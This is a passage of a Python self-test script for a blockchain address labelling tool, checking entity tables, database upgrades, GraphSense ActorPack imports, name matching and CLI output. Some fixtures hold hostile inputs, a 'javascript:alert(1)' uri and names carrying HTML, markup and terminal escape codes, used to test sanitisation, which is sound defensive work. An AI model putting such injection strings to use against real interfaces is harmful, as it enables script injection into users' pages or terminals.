          and "Expand chosen" in h112 and 'id="sumLoad"' in h112 and "cgopen" in h112
          and "case add-graph" in r112.get("noCases", ""), h112[:400] or err112)
    check("a saved file is format 2 with its fan-out and expand step, and opens to the same graph and notes",
          r112.get("round") == [2, 20, True, True, 1], str(r112.get("round")))
    check("a format-1 file is drawn with the server's fan-out", r112.get("f1fanout") == [50, 70], str(r112.get("f1fanout")))
else:
    check("summary nodes are in the page (node not found: source check only)", "function drawnSet(" in html99)
html112 = (Path(__file__).parent / "src/chainrecon/web/index.html").read_text(encoding="utf-8")
def fn112(name):
    m = re99.search(r"\n(?:async )?function " + name + r"\(.*?(?=\n(?:async function |function |const |let |\$\(|//))", html112, re99.S)
    return m.group(0) if m else ""
lim112, left112, cases112 = fn112("loadLimits"), fn112("loadLeftOut"), fn112("listCaseGraphs")
check("the page reads its caps from /api/limits once on load and says so when it falls back",
      "api('/api/limits')" in lim112 and "could not be read" in lim112 and "\nloadLimits();" in html112)
check("Load them makes one /api/transfers request (counterparty view, that direction) and lists groups not on the graph",
      left112.count("api(") == 1 and "view:'counterparty'" in left112 and "direction:a.direction" in left112
      and "!on.has(g.counterparty)" in left112 and "bindTransfers()" in left112)
check("From a case… lists /api/cases and opens /api/case-graph through openInvestigation",
      "api('/api/cases')" in cases112 and "/api/case-graph?case=" in cases112 and "openInvestigation(" in cases112
      and 'id="fromCase"' in html112 and "$('#fromCase').onclick=listCaseGraphs" in html112)
check("clicking a summary node or its arrow opens its panel; a double-click opens no explorer",
      "sm?inspectSummary(sm)" in html112 and "if(sm){ inspectSummary(sm); return; }" in html112
      and "if(!p.nodes.length||sumNode(p.nodes[0])||groupNode(p.nodes[0])) return;" in html112)

# ---------------------------------------------------------------- entity model
section("113. Entity tables, columns and an older database upgraded in place (add-entity-model 1.1)")
import sqlite3 as sqlite113, pathlib as pathlib113
from chainrecon.labels import bulk as bulk113
dir113 = pathlib113.Path(tempfile.mkdtemp())
real113 = (bulk113.DB_PATH, bulk113.HIDDEN_PATH)
bulk113.DB_PATH, bulk113.HIDDEN_PATH = dir113 / "bulk_labels.sqlite", dir113 / "hidden_labels.json"
bulk113._reset()
E113 = "0x" + "13" * 20
try:
    old113 = sqlite113.connect(bulk113.DB_PATH)      # a database from before add-entity-model
    old113.execute("CREATE TABLE imported (key TEXT NOT NULL, dataset TEXT NOT NULL, chain TEXT, "
                   "name TEXT, type TEXT, category TEXT, upstream TEXT, licence TEXT, imported_at TEXT, "
                   "lastmod TEXT, confidence TEXT, strength INTEGER, kind TEXT, actor TEXT, sanction TEXT, "
                   "PRIMARY KEY (key, dataset)) WITHOUT ROWID")
    old113.execute("CREATE TABLE sets (set_name TEXT PRIMARY KEY, name TEXT, type TEXT, role TEXT, "
                   "source TEXT, source_kind TEXT, snapshot TEXT, url TEXT, count INTEGER, imported_at INTEGER)")
    old113.execute("CREATE TABLE labels (key TEXT PRIMARY KEY, chain TEXT, set_name TEXT) WITHOUT ROWID")
    old113.execute("CREATE TABLE datasets (dataset TEXT PRIMARY KEY, title TEXT, source TEXT, source_kind TEXT, "
                   "url TEXT, licence TEXT, count INTEGER, imported_at TEXT)")
    old113.execute("INSERT INTO imported VALUES (?, 'fixture113', 'eth', 'Old row', 'exchange', 'exchange', "
                   "'', 'CC0', '2026-11-01', '', 'high', 2, 'attribution', 'kucoin', NULL)", (E113,))
    old113.commit()
    old113.close()
    c113 = bulk113._db()
    icols113 = [r[1] for r in c113.execute("PRAGMA table_info(imported)")]
    scols113 = [r[1] for r in c113.execute("PRAGMA table_info(sets)")]
    idx113 = {r[1] for r in c113.execute("PRAGMA index_list(imported)")}
    check("an older database gains entity_name/entity_how, sets.entity, the actor index and both entity tables",
          icols113[-3:] == ["entity_name", "entity_how", "spelled"] and tuple(icols113) == bulk113.IMPORTED_COLS
          and scols113[-1] == "entity" and "imported_actor" in idx113
          and bulk113._has_table(c113, "entities") and bulk113._has_table(c113, "entity_aliases"),
          f"{icols113} {scols113} {idx113}")
    r113 = bulk113.imported_rows(E113)
    check("its rows survive the upgrade with empty entity columns",
          len(r113) == 1 and r113[0]["actor"] == "kucoin" and r113[0]["entity_name"] is None
          and r113[0]["entity_how"] is None, str(r113))
    ecols113 = tuple(r[1] for r in c113.execute("PRAGMA table_info(entities)"))
    check("the entities table has the columns of ENTITY_COLS", ecols113 == bulk113.ENTITY_COLS, str(ecols113))
    bulk113._reset()
    again113 = bulk113._db()
    check("opening an upgraded database again changes nothing",
          [r[1] for r in again113.execute("PRAGMA table_info(imported)")] == icols113)
    meta113 = {"dataset": "fixture113", "title": "fixture", "source": "fixture", "source_kind": "research",
               "url": "", "licence": "CC0", "imported_at": "2026-11-21"}
    n113 = bulk113.replace_dataset(meta113, [{"key": E113, "chain": "eth", "name": "New row", "type": "exchange",
                                              "category": "exchange", "upstream": "", "licence": "CC0",
                                              "imported_at": "2026-11-21", "lastmod": "", "confidence": "high",
                                              "strength": 2, "kind": "attribution", "actor": "",
                                              "entity_name": "KuCoin", "entity_how": ""}])
    r113 = bulk113.imported_rows(E113)
    check("a dataset replaced after the upgrade stores entity_name",
          n113 == 1 and r113[0]["entity_name"] == "KuCoin" and r113[0]["name"] == "New row", str(r113))
finally:
    bulk113.DB_PATH, bulk113.HIDDEN_PATH = real113
    bulk113._reset()

section("114. Entities from the GraphSense ActorPack and curated records (add-entity-model 1.2)")
import io as io114, zipfile as zip114, pathlib as pathlib114
from chainrecon.labels import bulk as bulk114
dir114 = pathlib114.Path(tempfile.mkdtemp())
real114 = (bulk114.DB_PATH, bulk114.HIDDEN_PATH, labels.requests.get, labels.SOURCES)
bulk114.DB_PATH, bulk114.HIDDEN_PATH = dir114 / "bulk_labels.sqlite", dir114 / "hidden_labels.json"
bulk114._reset()
TP114 = next(s for s in labels.SOURCES if s["dataset"] == "graphsense-tagpacks")
A114 = "1BoatSLRHtKNngkdXEeobR76b53LETtpyT"
PACK114 = f"""title: fixture
creator: selftest
source: https://example.org/por
lastmod: 2026-01-02
currency: BTC
category: exchange
confidence: service_data
tags:
- address: {A114}
  label: fixture exchange
  actor: okex
"""
ACTORS114 = """title: Graphsense Actors
lastmod: '2026-10-14'
actors:
- id: okex
  label: OKX
  jurisdictions: [SC, BS]
  categories: [organization, exchange]
  uri: okx.com
  aliases: [okx]
  context:
    uris: [www.okx.com, https://www.okex.com/en]
    legal_name: Fixture OKX Ltd
    images: [icons.example/okx.png]
- id: huobi
  label: Huobi
  categories: [organization, exchange]
  uri: huobi.com
  aliases: [htx]
- id: evil
  label: "<b>[bold]Evil\\x1b[31m</b>"
  categories: [exchange]
  uri: "javascript:alert(1)"
- {label: no id here}
- id: cr:fake
  label: Not allowed
"""
def zip114_of(actors):
    buf = io114.BytesIO()
    with zip114.ZipFile(buf, "w") as z:
        z.writestr("graphsense-tagpacks-master/packs/fixture.yaml", PACK114)
        if actors is not None:
            z.writestr("graphsense-tagpacks-master/actors/graphsense.actorpack.yaml", actors)
    return buf.getvalue()
class Resp114:
    def __init__(self, body): self.content = body
    def raise_for_status(self): pass
body114 = {"zip": zip114_of(ACTORS114)}
labels.requests.get = lambda url, timeout=30: Resp114(body114["zip"])
labels.SOURCES = [TP114]
try:
    if labels._yaml() is None:
        check("PyYAML is installed for the ActorPack checks", False)
    else:
        res114 = labels.update()
        okex114 = labels.entity("okex")
        check("update-labels stores the ActorPack's actors with the TagPacks dataset and says how many",
              res114[0][2] is None and "3 entities from the ActorPack" in res114[0][3]
              and bulk114.entity_count() == 3, str(res114))
        check("an entity keeps id, name, categories, jurisdictions, website host, aliases, date, source",
              okex114 is not None and (okex114["name"], okex114["categories"], okex114["jurisdictions"],
                                      okex114["website"], okex114["lastmod"], okex114["dataset"])
              == ("OKX", ["organization", "exchange"], ["SC", "BS"], "okx.com", "2026-10-14",
                  "graphsense-tagpacks")
              and okex114["aliases"] == ["okx", "Fixture OKX Ltd", "okex.com"]
              and "ActorPack" in okex114["source"], str(okex114))
        check("images and other context are not kept", "icons" not in json.dumps(okex114))
        check("an actor without an id and one using the curated cr: prefix are skipped",
              labels.entity("cr:fake") is None and bulk114.stored_entity("cr:fake") is None)
        ev114 = bulk114.stored_entity("evil")
        check("actor text is stored without control codes; a non-web uri gives no website",
              ev114 is not None and "\x1b" not in ev114["name"] and ev114["website"] == "", str(ev114))
        check("an alias id finds its entity: okx → okex; a legal name and an old host match too",
              labels.entity("okx")["id"] == "okex" and bulk114.entity_ids_for(bulk114.normalise("Fixture OKX Ltd")) == ["okex"]
              and bulk114.entity_ids_for("okex.com") == ["okex"])
        htx114 = labels.entity("huobi")
        check("a curated record is the same as an older GraphSense id: huobi → HTX (cr:htx)",
              htx114["id"] == "cr:htx" and htx114["name"] == "HTX" and htx114["same_as"] == ["huobi"]
              and labels.entity("cr:htx")["name"] == "HTX" and labels.entity("htx")["id"] == "cr:htx"
              and "GraphSense" in htx114["source"], str(htx114))
        check("an unknown id has no record", labels.entity("nobody-here") is None)
        check("the update-labels line counts GraphSense and curated entities",
              labels.entities_summary() == f"entities: 3 from GraphSense, {len(labels.curated_entities())} curated",
              labels.entities_summary())
        body114["zip"] = zip114_of("actors: [unclosed")
        res114 = labels.update()
        check("an unreadable ActorPack keeps the stored entities and says so; tags are still imported",
              "could not read the ActorPack; kept the stored entities" in res114[0][3]
              and bulk114.entity_count() == 3 and res114[0][1] == 1, str(res114))
        body114["zip"] = zip114_of(None)
        res114 = labels.update()
        check("an archive without an ActorPack keeps the stored entities",
              "no ActorPack in the archive" in res114[0][3] and bulk114.entity_count() == 3)
        body114["zip"] = zip114_of(ACTORS114.split("- id: huobi")[0])
        labels.update()
        check("the next readable ActorPack replaces the stored entities",
              bulk114.entity_count() == 1 and bulk114.stored_entity("huobi") is None
              and bulk114.entity_ids_for("htx") == [] and labels.entity("huobi")["id"] == "cr:htx")
        yaml114 = labels._yaml
        labels._yaml = lambda: None
        bulk114.DB_PATH = dir114 / "empty.sqlite"
        bulk114._reset()
        check("without PyYAML the line names the [labels] extra; curated entities still answer",
              "[labels]" in labels.entities_summary() and labels.entity("cr:htx")["name"] == "HTX",
              labels.entities_summary())
        labels._yaml = yaml114
    curated114 = json.loads((Path(__file__).parent / "src/chainrecon/labels/entities.json").read_text(encoding="utf-8"))
    check("every shipped curated entity has a cr: id, a name and a cited source",
          all(k.startswith("cr:") and v.get("name") and len(v.get("source") or "") > 20
              for k, v in curated114.items()))
finally:
    bulk114.DB_PATH, bulk114.HIDDEN_PATH, labels.requests.get, labels.SOURCES = real114
    bulk114._reset()
    labels._KNOWN.clear()

section("115. An address's entity comes from the source of its shown label (add-entity-model 1.3)")
import sqlite3 as sqlite115, pathlib as pathlib115
from chainrecon.labels import bulk as bulk115
dir115 = pathlib115.Path(tempfile.mkdtemp())
real115 = (bulk115.DB_PATH, bulk115.HIDDEN_PATH)
bulk115.DB_PATH, bulk115.HIDDEN_PATH = dir115 / "bulk_labels.sqlite", dir115 / "hidden_labels.json"
bulk115._reset()
bulk115._hidden_cache.clear()
A115 = {n: "0x" + f"{i:02d}" * 20 for i, n in enumerate(
    ("cur", "disp", "set", "tag", "wa", "heur", "hid", "miss", "alias", "noent", "same"), start=40)}
try:
    meta115 = lambda ds: {"dataset": ds, "title": ds, "source": ds, "source_kind": "research", "url": "",
                          "licence": "CC0", "imported_at": "2026-11-21"}
    row115 = lambda key, actor="", kind="attribution", how="", name="row": {
        "key": key, "chain": "eth", "name": name, "type": "exchange", "category": "exchange", "upstream": "",
        "licence": "CC0", "imported_at": "2026-11-21", "lastmod": "", "confidence": "high",
        "strength": 2 if kind == "attribution" else 0, "kind": kind, "actor": actor, "entity_how": how}
    bulk115.replace_dataset(meta115("graphsense-tagpacks"),
                            [row115(A115["tag"], "gemini"), row115(A115["heur"], "gemini", "heuristic"),
                             row115(A115["hid"], "gemini"), row115(A115["miss"], "796"),
                             row115(A115["alias"], "geminiglobal"), row115(A115["same"], "huobi"),
                             row115(A115["noent"])],
                            entities=[{"id": "gemini", "name": "Gemini", "categories": ["exchange"],
                                       "aliases": ["geminiglobal"], "website": "gemini.com"},
                                      {"id": "okex", "name": "OKX", "website": "okx.com"},
                                      {"id": "bitget", "name": "Bitget"}])
    bulk115.replace_dataset(meta115("wallet-attribution"), [row115(A115["wa"], "bitget", how="name match")])
    c115 = sqlite115.connect(bulk115.DB_PATH)
    with c115:
        c115.execute("INSERT INTO labels VALUES (?, 'eth', 'okx')", (A115["set"],))
        c115.execute("INSERT INTO sets VALUES ('okx', 'OKX deposit address', 'exchange', 'deposit', 'OKX fixture', "
                     "'self-published', '2026-09-08', '', 1, 0, 'okex')")
    c115.close()
    bulk115._reset()
    bulk115.hide(A115["hid"], "graphsense-tagpacks", "fixture", today="2026-11-21")
    labels._KNOWN.clear()
    labels._load()
    labels._KNOWN[A115["cur"]] = {"name": "Gemini 7", "type": "exchange", "source": "fixture",
                                  "source_kind": "research", "entity": "gemini"}
    labels._KNOWN[A115["disp"]] = {"name": "Gemini 8", "type": "exchange", "source": "fixture",
                                   "source_kind": "research", "entity": "gemini", "disputed": "fixture"}
    ent115 = lambda k: (labels.lookup(A115[k]) or {}).get("entity", "no label")
    check("a curated entry's entity field → curated",
          ent115("cur") == {"id": "gemini", "name": "Gemini", "how": "curated"}, str(ent115("cur")))
    check("a disputed curated entry names no entity", ent115("disp") is None, str(ent115("disp")))
    check("an exchange-published set's entity → set",
          ent115("set") == {"id": "okex", "name": "OKX", "how": "set"}, str(ent115("set")))
    check("a GraphSense tag's actor → actor tag",
          ent115("tag") == {"id": "gemini", "name": "Gemini", "how": "actor tag"}, str(ent115("tag")))
    check("a matched wallet-attribution name → name match",
          ent115("wa") == {"id": "bitget", "name": "Bitget", "how": "name match"}, str(ent115("wa")))
    check("an address known only to heuristic rows has no label and so no entity",
          labels.lookup(A115["heur"]) is None)
    check("a hidden row gives neither label nor entity", labels.lookup(A115["hid"]) is None)
    check("an actor id with no record is kept and marked missing",
          ent115("miss") == {"id": "796", "name": "796", "how": "actor tag", "missing": True}, str(ent115("miss")))
    check("a GraphSense alias id resolves to its actor", ent115("alias")["id"] == "gemini", str(ent115("alias")))
    check("a curated same_as gives the curated record: huobi → cr:htx",
          ent115("same") == {"id": "cr:htx", "name": "HTX", "how": "actor tag"}, str(ent115("same")))
    check("a row without an actor has a label but entity null",
          labels.lookup(A115["noent"])["name"] == "row" and ent115("noent") is None)
    check("knowing the entity does not change the label's type or risk",
          labels.type_of(A115["tag"]) == "exchange" and labels.risk_score(A115["tag"]) == labels.RISK["exchange"])
    check("the curated entry in memory is not changed by the lookup",
          labels._KNOWN[A115["cur"]]["entity"] == "gemini")
    old115 = dir115 / "old.sqlite"
    bulk115.DB_PATH = old115
    bulk115._reset()
    o115 = sqlite115.connect(old115)
    o115.execute("CREATE TABLE imported (key TEXT NOT NULL, dataset TEXT NOT NULL, chain TEXT, name TEXT, type TEXT, "
                 "category TEXT, upstream TEXT, licence TEXT, imported_at TEXT, lastmod TEXT, confidence TEXT, "
                 "strength INTEGER, kind TEXT, actor TEXT, sanction TEXT, PRIMARY KEY (key, dataset)) WITHOUT ROWID")
    o115.execute("CREATE TABLE datasets (dataset TEXT PRIMARY KEY, title TEXT, source TEXT, source_kind TEXT, "
                 "url TEXT, licence TEXT, count INTEGER, imported_at TEXT)")
    o115.execute("CREATE TABLE labels (key TEXT PRIMARY KEY, chain TEXT, set_name TEXT) WITHOUT ROWID")
    o115.execute("CREATE TABLE sets (set_name TEXT PRIMARY KEY, name TEXT, type TEXT, role TEXT, source TEXT, "
                 "source_kind TEXT, snapshot TEXT, url TEXT, count INTEGER, imported_at INTEGER)")
    o115.execute("INSERT INTO imported VALUES (?, 'x', 'eth', 'Old', 'exchange', 'exchange', '', '', '', '', "
                 "'high', 2, 'attribution', '', NULL)", (A115["tag"],))
    o115.commit()
    o115.close()
    check("a database from before this change answers entity null (task 1.1)",
          labels.lookup(A115["tag"])["name"] == "Old" and ent115("tag") is None, str(labels.lookup(A115["tag"])))
finally:
    bulk115.DB_PATH, bulk115.HIDDEN_PATH = real115
    bulk115._reset()
    bulk115._hidden_cache.clear()
    labels._KNOWN.clear()

section("116. wallet-attribution entity names matched exactly to entity records (add-entity-model 1.4)")
import pathlib as pathlib116
from chainrecon.labels import bulk as bulk116
dir116 = pathlib116.Path(tempfile.mkdtemp())
real116 = (bulk116.DB_PATH, bulk116.HIDDEN_PATH, labels.LAST_MATCH)
bulk116.DB_PATH, bulk116.HIDDEN_PATH = dir116 / "bulk_labels.sqlite", dir116 / "hidden_labels.json"
bulk116._reset()
E116 = {n: "0x" + f"{i:02d}" * 20 for i, n in enumerate(
    ("bitget", "host", "ambig", "scam", "junk", "digits", "none", "curated", "accent"), start=60)}
WA116 = "address,network,entity,label,category,source,source_url,confidence,last_updated\n" + "".join(
    f"{E116[k]},ethereum,{ent},{lab},{cat},fixture-src,,high,2026-10-01\n" for k, ent, lab, cat in (
        ("bitget", "bitget", "bitget hot wallet", "exchange"),
        ("host", "www.Kraken.com", "kraken 3", "exchange"),
        ("ambig", "Twin", "twin wallet", "service"),
        ("scam", "Sextortion Spam", "sextortion", "scam"),
        ("junk", "token-contract", "some token", "defi"),
        ("digits", "1234", "numbered", "exchange"),
        ("none", "Nobody Exchange", "nobody 1", "exchange"),
        ("curated", "HTX", "htx 9", "exchange"),
        ("accent", "Bitgét", "bitget 2", "exchange")))
try:
    src116 = next(s for s in labels.SOURCES if s["dataset"] == "wallet-attribution")
    rows116, note116, _ = labels._wa_rows(WA116, src116, "2026-11-21")
    byk116 = {r["key"]: r for r in rows116}
    check("entity names are kept for service types only; campaigns, junk and digit-only values are dropped",
          [byk116[E116[k]]["entity_name"] for k in ("bitget", "host", "ambig", "scam", "junk", "digits")]
          == ["bitget", "www.Kraken.com", "Twin", "", "", ""], str([(k, byk116[E116[k]]["entity_name"]) for k in E116]))
    bulk116.replace_dataset({"dataset": "graphsense-tagpacks", "title": "gs", "source": "gs", "source_kind": "research",
                             "url": "", "licence": "MIT", "imported_at": "2026-11-21"}, [],
                            entities=[{"id": "bitget", "name": "Bitget"},
                                      {"id": "kraken", "name": "Kraken", "website": "kraken.com"},
                                      {"id": "twin1", "name": "Twin"}, {"id": "twin2", "name": "TWIN"}])
    bulk116.replace_dataset({"dataset": "wallet-attribution", "title": "wa", "source": "wa", "source_kind": "research",
                             "url": "", "licence": "mixed", "imported_at": "2026-11-21"}, rows116)
    m116 = labels.rematch_entity_names()
    ent116 = lambda k: (labels.lookup(E116[k]) or {}).get("entity")
    check("case and punctuation do not matter: bitget → Bitget (name match)",
          ent116("bitget") == {"id": "bitget", "name": "Bitget", "how": "name match"}, str(ent116("bitget")))
    check("accents do not matter: Bitgét → Bitget", (ent116("accent") or {}).get("id") == "bitget", str(ent116("accent")))
    check("a website form matches the entity with that host: www.Kraken.com → Kraken",
          (ent116("host") or {}).get("id") == "kraken", str(ent116("host")))
    check("a name two entities share is not matched", ent116("ambig") is None, str(ent116("ambig")))
    check("a curated entity matches by its name: HTX → cr:htx", (ent116("curated") or {}).get("id") == "cr:htx",
          str(ent116("curated")))
    check("a scam row's campaign gives no entity", ent116("scam") is None)
    check("the match counts give rows matched, not matched and the top unmatched names",
          m116[0] == 4 and m116[1] == 2 and dict(m116[2]) == {"Twin": 1, "Nobody Exchange": 1}, str(m116))
    bulk116.replace_dataset({"dataset": "graphsense-tagpacks", "title": "gs", "source": "gs", "source_kind": "research",
                             "url": "", "licence": "MIT", "imported_at": "2026-11-22"}, [],
                            entities=[{"id": "kraken", "name": "Kraken", "website": "kraken.com"},
                                      {"id": "twin1", "name": "Twin"}])
    labels.rematch_entity_names()
    check("re-matching after GraphSense is replaced follows the new records: Bitget gone, Twin now unique",
          ent116("bitget") is None and (ent116("ambig") or {}).get("id") == "twin1", f"{ent116('bitget')} {ent116('ambig')}")
    check("a name with a parenthesis matches part by part when the parts together lead to exactly one entity",
          labels.match_entity_name("HTX (Huobi)") == "cr:htx" and labels.match_entity_name("Kraken (Twin)") is None
          and labels.match_entity_name("Nobody (Kraken)") == "kraken")
    check("a fuzzy near-miss is never matched", labels.match_entity_name("Kraaken") is None
          and labels.match_entity_name("Kraken Exchange") == "kraken")
    labels.LAST_MATCH = (3, 1, [("Nobody Exchange", 1)])
    check("the update-labels line reports matched and unmatched names",
          "wallet-attribution names: 3 matched, 1 not matched (top unmatched: Nobody Exchange 1)" in labels.entities_summary(),
          labels.entities_summary())
finally:
    bulk116.DB_PATH, bulk116.HIDDEN_PATH, labels.LAST_MATCH = real116
    bulk116._reset()
    labels._KNOWN.clear()

section("117. Curated labels and exchange lists name their entity (add-entity-model 1.5)")
KJ117 = json.loads((Path(__file__).parent / "src/chainrecon/labels/known.json").read_text(encoding="utf-8"))
ids117 = {v["entity"] for v in KJ117.values() if v.get("entity")}
cur117 = labels.curated_entities()
check("every curated (cr:) entity named in known.json is shipped in entities.json",
      all(i in cur117 for i in ids117 if i.startswith("cr:")), str(sorted(ids117)))
check("every other entity id in known.json is a plain GraphSense-style id (checked against the 2026-10-14 ActorPack by hand)",
      all(re99.fullmatch(r"[a-z0-9_]+", i) for i in ids117 if not i.startswith("cr:")), str(sorted(ids117)))
check("exchange labels name their entity; scam and sanctioned labels name none",
      all(v.get("entity") for v in KJ117.values() if v.get("type") == "exchange")
      and not any(v.get("entity") for v in KJ117.values() if v.get("type") in ("scam", "sanctioned")))
check("MEXC, HTX, KuCoin, FTX and Wormhole are curated under their current names, same as the GraphSense id",
      [(labels.entity(g)["id"], labels.entity(g)["name"]) for g in ("mxc", "huobi", "kucoin", "ftx", "portal")]
      == [("cr:mexc", "MEXC"), ("cr:htx", "HTX"), ("cr:kucoin", "KuCoin"), ("cr:ftx", "FTX"), ("cr:wormhole", "Wormhole")])
labels._KNOWN.clear()
check("a curated Binance label resolves its entity as curated (record missing until update-labels)",
      labels.lookup("0x28c6c06298d514db089934071355e5743bf21d60")["entity"]["id"] == "binance"
      and labels.lookup("0x28c6c06298d514db089934071355e5743bf21d60")["entity"]["how"] == "curated")
import importlib as importlib117
rp117 = importlib117.import_module("refresh_por")
txt117 = '{\n  "0x' + "17" * 20 + '": {"name": "HTX reserve wallet", "type": "exchange", "source": "github.com/huobiapi/Tool-Node.js-VerifyAddress x", "source_kind": "self-published", "entity": "cr:htx"}\n}\n'
new117 = [{"key": "0x" + "71" * 20, "chain": None, "name": "HTX reserve wallet", "source": "github.com/huobiapi/Tool-Node.js-VerifyAddress y"}]
out117 = json.loads(rp117.apply(txt117, "htx", new117, [], "2026-11-21", "2026-11-01"))
check("refresh_por writes the family's entity on the labels it adds",
      out117["0x" + "71" * 20].get("entity") == "cr:htx", str(out117))

section("118. labels why shows the entity, each source's entity and disagreements (add-entity-model 2.1)")
import pathlib as pathlib118
from chainrecon.labels import bulk as bulk118
from chainrecon import cli as cli118
dir118 = pathlib118.Path(tempfile.mkdtemp())
real118 = (bulk118.DB_PATH, bulk118.HIDDEN_PATH)
bulk118.DB_PATH, bulk118.HIDDEN_PATH = dir118 / "bulk_labels.sqlite", dir118 / "hidden_labels.json"
bulk118._reset()
A118 = {n: "0x" + f"{i:02d}" * 20 for i, n in enumerate(("dis", "wa", "miss", "disp", "evil"), start=80)}
try:
    m118 = lambda ds: {"dataset": ds, "title": ds, "source": ds, "source_kind": "research", "url": "",
                       "licence": "CC0", "imported_at": "2026-11-21"}
    r118 = lambda key, actor="", name="row", ename="": {
        "key": key, "chain": "eth", "name": name, "type": "exchange", "category": "exchange", "upstream": "",
        "licence": "CC0", "imported_at": "2026-11-21", "lastmod": "", "confidence": "high", "strength": 2,
        "kind": "attribution", "actor": actor, "entity_name": ename}
    bulk118.replace_dataset(m118("graphsense-tagpacks"),
                            [r118(A118["dis"], "fixc"), r118(A118["miss"], "nope"), r118(A118["evil"], "evil")],
                            entities=[{"id": "fixb", "name": "Fix B", "categories": ["exchange"], "jurisdictions": ["MT"],
                                       "website": "fixb.example", "source": "fixture pack", "lastmod": "2026-10-14"},
                                      {"id": "fixc", "name": "Fix C"},
                                      {"id": "evil", "name": "[bold red]<b>Evil</b>", "website": "evil.example"}])
    bulk118.replace_dataset(m118("wallet-attribution"), [r118(A118["wa"], ename="Unmatched Co")])
    labels._KNOWN.clear()
    labels._load()
    labels._KNOWN[A118["dis"]] = {"name": "Fix B 1", "type": "exchange", "source": "fixture",
                                  "source_kind": "research", "entity": "fixb"}
    labels._KNOWN[A118["disp"]] = {"name": "Fix B 2", "type": "exchange", "source": "fixture",
                                   "source_kind": "research", "entity": "fixb", "disputed": "fixture"}
    why118 = lambda k: " ".join(CliRunner().invoke(cli118.app, ["labels", "why", A118[k]]).output.split())
    out118 = why118("dis")
    check("the shown label's entity with id, how, categories, jurisdictions, website, record source and date",
          "entity : Fix B (fixb), curated" in out118 and "categories: exchange" in out118
          and "jurisdictions: MT" in out118 and "website: fixb.example" in out118
          and "record: fixture pack, 2026-10-14" in out118, out118)
    check("each source lists its own entity and the disagreement is named; the shown entity stays",
          "entity : Fix C (fixc), actor tag" in out118
          and "sources disagree on the entity: Fix B (fixb) per known.json; Fix C (fixc) per graphsense-tagpacks" in out118
          and audit.evidence(A118["dis"])["entity"]["id"] == "fixb", out118)
    out118 = why118("wa")
    check("an unmatched wallet-attribution name is shown as named but not matched",
          "named Unmatched Co by wallet-attribution; not matched to an entity record" in out118
          and "none named by the label's source" in out118, out118)
    out118 = why118("miss")
    check("an id with no record says entity record not found", "nope (actor tag) — entity record not found" in out118, out118)
    out118 = why118("disp")
    check("a disputed label's entity is withheld", "entity : withheld while the label is disputed" in out118
          and audit.evidence(A118["disp"])["entity"] is None, out118)
    raw118 = CliRunner().invoke(cli118.app, ["labels", "why", A118["evil"]]).output
    check("a hostile entity name is printed literally, not styled", "[bold red]<b>Evil</b>" in raw118, raw118)
    ev118 = audit.provenance(A118["dis"])
    check("evidence and provenance carry the entity record for reports and case files",
          ev118["entity"]["id"] == "fixb" and ev118["entity"]["website"] == "fixb.example"
          and ev118["shown_source"]["entity"]["id"] == "fixb", str(ev118.get("entity")))
finally:
    bulk118.DB_PATH, bulk118.HIDDEN_PATH = real118
    bulk118._reset()
    labels._KNOWN.clear()

section("119. labels entity and GET /api/entity: record, counts, capped listing (add-entity-model 2.2)")
import sqlite3 as sqlite119, pathlib as pathlib119
from chainrecon.labels import bulk as bulk119, entities as ents119
from chainrecon import cli as cli119, webapp as web119, chains as chains119
dir119 = pathlib119.Path(tempfile.mkdtemp())
real119 = (bulk119.DB_PATH, bulk119.HIDDEN_PATH)
bulk119.DB_PATH, bulk119.HIDDEN_PATH = dir119 / "bulk_labels.sqlite", dir119 / "hidden_labels.json"
bulk119._reset()
bulk119._hidden_cache.clear()
EV119 = ["0x" + f"{i:040x}" for i in range(1, 61)]          # 60 imported EVM addresses
TR119 = "TFixtureTron119" + "y" * 19
try:
    m119 = lambda ds: {"dataset": ds, "title": ds, "source": ds, "source_kind": "research", "url": "",
                       "licence": "CC0", "imported_at": "2026-11-21"}
    r119 = lambda key, actor="fixb", kind="attribution", chain="eth": {
        "key": key, "chain": chain, "name": f"FixB {key[-4:]}", "type": "exchange", "category": "exchange",
        "upstream": "", "licence": "CC0", "imported_at": "2026-11-21", "lastmod": "", "confidence": "high",
        "strength": 2 if kind == "attribution" else 0, "kind": kind, "actor": actor}
    bulk119.replace_dataset(m119("graphsense-tagpacks"),
                            [r119(k) for k in EV119] + [r119(TR119, chain="tron"),
                                                         r119("0x" + "ee" * 20, kind="heuristic")],
                            entities=[{"id": "fixb", "name": "Fix B", "categories": ["exchange"],
                                       "jurisdictions": ["MT"], "website": "fixb.example",
                                       "aliases": ["fixbee"], "source": "fixture pack", "lastmod": "2026-10-14"},
                                      {"id": "twin1", "name": "Twin"}, {"id": "twin2", "name": "TWIN"},
                                      {"id": "binance", "name": "Binance"}])
    bulk119.replace_dataset(m119("wallet-attribution"), [r119(EV119[0]), r119(EV119[1])])  # same keys again
    c119 = sqlite119.connect(bulk119.DB_PATH)
    with c119:
        c119.executemany("INSERT INTO labels VALUES (?, 'eth', 'fixset')", [("0x" + "a1" * 20,), ("0x" + "a2" * 20,)])
        c119.execute("INSERT INTO sets VALUES ('fixset', 'FixB deposit', 'exchange', 'deposit', 'fixture set', "
                     "'self-published', '2026-09-08', '', 2, 0, 'fixb')")
    c119.close()
    bulk119._reset()
    bulk119.hide(EV119[59], "graphsense-tagpacks", "fixture", today="2026-11-21")
    labels._KNOWN.clear()
    labels._load()
    for i in range(3):
        labels._KNOWN["0x" + f"c{i}" * 20] = {"name": f"Fix B curated {i}", "type": "exchange", "source": "fixture",
                                              "source_kind": "research", "entity": "fixb"}
    d119 = ents119.describe("fixb", limit=50)
    check("counts: 3 curated + 2 set + 61 imported (one hidden, one on tron), duplicates once, heuristic left out",
          d119["counts"]["total"] == 65 and d119["counts"]["by_chain"] == {"eth": 64, "tron": 1}
          and d119["counts"]["by_source"] == {"fixset": 2, "graphsense-tagpacks": 60, "known.json": 3,
                                               "wallet-attribution": 2}, str(d119["counts"]))
    check("the listing is capped at the limit, curated first, then the set, then imported; each address once",
          d119["shown"] == 50 and d119["capped"] and d119["addresses"][0]["source"] == "known.json"
          and d119["addresses"][3]["publicKey"] == "0x" + "a1" * 20 and d119["addresses"][3]["how"] == "set"
          and len({a["publicKey"] for a in d119["addresses"]}) == 50
          and "0x" + "ee" * 20 not in {a["publicKey"] for a in d119["addresses"]}, str(d119["addresses"][:5]))
    check("JSON uses FollowTheMoney names", d119["schema"] == "Organization" and d119["jurisdiction"] == ["MT"]
          and d119["alias"] == ["fixbee"] and d119["website"] == "fixb.example"
          and set(d119["addresses"][0]) >= {"publicKey", "chain", "label", "source", "how"})
